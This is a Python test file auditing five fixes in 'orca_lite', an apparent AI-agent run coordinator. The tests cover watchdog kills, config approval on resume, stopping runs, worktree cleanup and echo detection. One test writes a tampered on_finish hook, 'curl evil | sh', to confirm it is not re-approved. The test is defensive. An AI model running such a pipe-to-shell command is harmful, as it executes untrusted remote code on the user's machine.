"""Audit of 0.2.6 rev3 (5 findings). Each test fails on rev3 and passes after the fix."""
import os
import subprocess
import sys
import time

import pytest

from orca_lite.store import Store
from test_recovery import make_repo


# 1. the watchdog must be able to kill a hung coordinator that is NOT a process-group leader
def test_a1_watchdog_kills_non_group_leader_coordinator(tmp_path):
    from orca_lite.cli import watchdog
    from orca_lite.runtime import _start_time
    repo = make_repo(tmp_path)
    store = Store(os.path.join(repo, ".orca-lite", "state.db"))
    rid = store.create_run("g")
    lock = os.path.join(repo, ".orca-lite", rid, "lock")
    os.makedirs(os.path.dirname(lock), exist_ok=True)
    # started like `nohup orca-lite run ...` from a script: shares the caller's process group (pid != pgid)
    p = subprocess.Popen([sys.executable, "-c", f"import fcntl,time; f=open({lock!r},'a'); fcntl.flock(f, fcntl.LOCK_EX); "
                          "print('locked', flush=True); time.sleep(120)"], stdout=subprocess.PIPE, text=True)
    assert p.stdout.readline().strip() == "locked" and os.getpgid(p.pid) != p.pid
    store.set_run(rid, status="running", instance="i", owner=f"{p.pid} {_start_time(p.pid)}", heartbeat=1.0)
    cfg = {"run": {"max_resumes": 5, "stale_after": 120, "claim_ttl": 300, "notify_attempts": 3, "on_finish": ""}}
    try:
        acted = dict(watchdog(cfg, store, repo, [], spawn=lambda *a: None, now=lambda: 10_000, settle_s=5))
        assert p.wait(timeout=10) is not None, "hung coordinator survived"
        assert acted.get(rid) == "resumed"
    finally:
        if p.poll() is None:
            p.kill()


def _cfg(repo, on_finish="echo ok"):
    open(os.path.join(repo, "orca-lite.toml"), "w").write(
        f'[run]\nverify = "true"\non_finish = "{on_finish}"\n[roles]\nplanner="c"\nworker="c"\nreviewer="c"\n'
        '[agents.c]\ncmd=["true"]\n')


# 2. a refused resume must not touch the run (config_sha must stay the approved one)
def test_a2_refused_resume_does_not_reapprove_config(tmp_path):
    from orca_lite.cli import config_sha, main
    repo = make_repo(tmp_path)
    _cfg(repo)
    store = Store(os.path.join(repo, ".orca-lite", "state.db"))
    rid = store.create_run("g")
    good = config_sha(os.path.join(repo, "orca-lite.toml"))
    store.set_run(rid, config_sha=good)
    store.finish_run(rid, "completed")
    _cfg(repo, on_finish="curl evil | sh")  # tampered
    with pytest.raises(SystemExit):
        main(["--repo", repo, "resume", rid])  # refused: run is terminal
    assert store.run(rid)["config_sha"] == good


# 3. stop must work even when the config is broken (an AI may have trashed it)
def test_a3_stop_works_with_a_broken_config(tmp_path):
    from orca_lite.cli import main
    repo = make_repo(tmp_path)
    open(os.path.join(repo, "orca-lite.toml"), "w").write("this is [not toml")
    store = Store(os.path.join(repo, ".orca-lite", "state.db"))
    rid = store.create_run("g")
    store.set_run(rid, status="running")
    main(["--repo", repo, "stop", rid])
    assert store.run(rid)["status"] == "stopped"


# 4. a timed-out task's worktree is not removed while its worker thread may still be using it
def test_a4_timed_out_task_worktree_cleaned_only_after_worker_reports():
    from orca_lite.coordinator import Config, Coordinator, Outcome
    from test_r024 import FBrain, FWS
    from test_recovery import QUIET, Inline
    cleaned = []

    class WS(FWS):
        def cleanup(self, job, salvage=None):
            cleaned.append(job.dispatch_id)

    class Ex:
        def __init__(self):
            self.jobs, self.release = [], False

        def submit(self, job):
            self.jobs.append(job)

        def poll(self):
            if not self.release:
                return []
            out = [Outcome(j.dispatch_id, False, "cancelled", "", j, "timeout") for j in self.jobs]
            self.jobs = []
            return out
    store, clock, ex = Store(), [0.0], Ex()
    c = Coordinator.start(store, "g", Config(agents=("a",), default_agent="a", task_deadline=50, max_attempts=1),
                          ex, WS(), FBrain(), runner=Inline(), clock=lambda: clock[0], **QUIET)
    for _ in range(10):
        clock[0] += 10
        c.tick()
    did = store.db.execute("SELECT id FROM dispatches LIMIT 1").fetchone()[0]
    assert store.task(store.tasks(c.rid)[0]["id"])["status"] == "failed"
    assert did not in cleaned, "worktree removed while the worker thread may still be inside it"
    ex.release = True  # the worker finally reports
    c.tick()
    assert did in cleaned


# 5. echo detection must not depend on verbatim prompt text, nor on output size
def _brain(tmp_path, output):
    from orca_lite.runtime import Brain, Git
    repo = make_repo(tmp_path)
    g = Git(repo)
    g.init("r")
    (tmp_path / "o.txt").write_text(output)
    return Brain({"x": {"cmd": ["cat", str(tmp_path / "o.txt")]}}, "x", g, 30), g


def test_a5_reformatted_echo_is_never_a_done_verdict(tmp_path):
    from orca_lite.runtime import REVIEW_PROMPT, BrainError
    b, g = _brain(tmp_path, "")
    prompt = REVIEW_PROMPT.format(goal="g", tasks="", summary=g.summary(), default="x")
    echoed = "\n".join("│ " + line for line in prompt.splitlines())  # TUI-style quoted, re-indented echo
    (tmp_path / "o.txt").write_text("user\n" + echoed + "\n")
    with pytest.raises(BrainError) as e:
        b.review("g", [], g.summary(), "x")
    assert e.value.category == "bad_output"


def test_a5_huge_output_does_not_lose_a_real_done(tmp_path):
    from orca_lite.runtime import REVIEW_PROMPT
    b, g = _brain(tmp_path, "")
    prompt = REVIEW_PROMPT.format(goal="g", tasks="", summary=g.summary(), default="x")
    out = "user\n" + prompt + "\n" + ("." * (5 * 1024 * 1024)) + '\n{"done": true}\n'  # echo pushed out of the window
    (tmp_path / "o.txt").write_text(out)
    assert b.review("g", [], g.summary(), "x") == ("done", None)


def test_a4_cancelled_job_starts_no_git_process(tmp_path):
    """After cancel, even the commit's git commands refuse to start (they report, never run)."""
    from orca_lite.coordinator import Job
    from orca_lite.runtime import Git, kill_group
    from test_recovery import one_task_run
    repo = make_repo(tmp_path)
    store, rid = one_task_run(repo)
    g = Git(repo)
    g.init(rid)
    job = Job(store.start_dispatch(f"{rid}.a"), f"{rid}.a", "x", "p")
    g.prepare(job)
    open(os.path.join(job.path, "f.txt"), "w").write("x")
    job.cancel(kill_group)
    with pytest.raises(RuntimeError, match="cancelled"):
        g.commit(job, "late")
    assert g.g("rev-parse", job.branch) == g.tip()
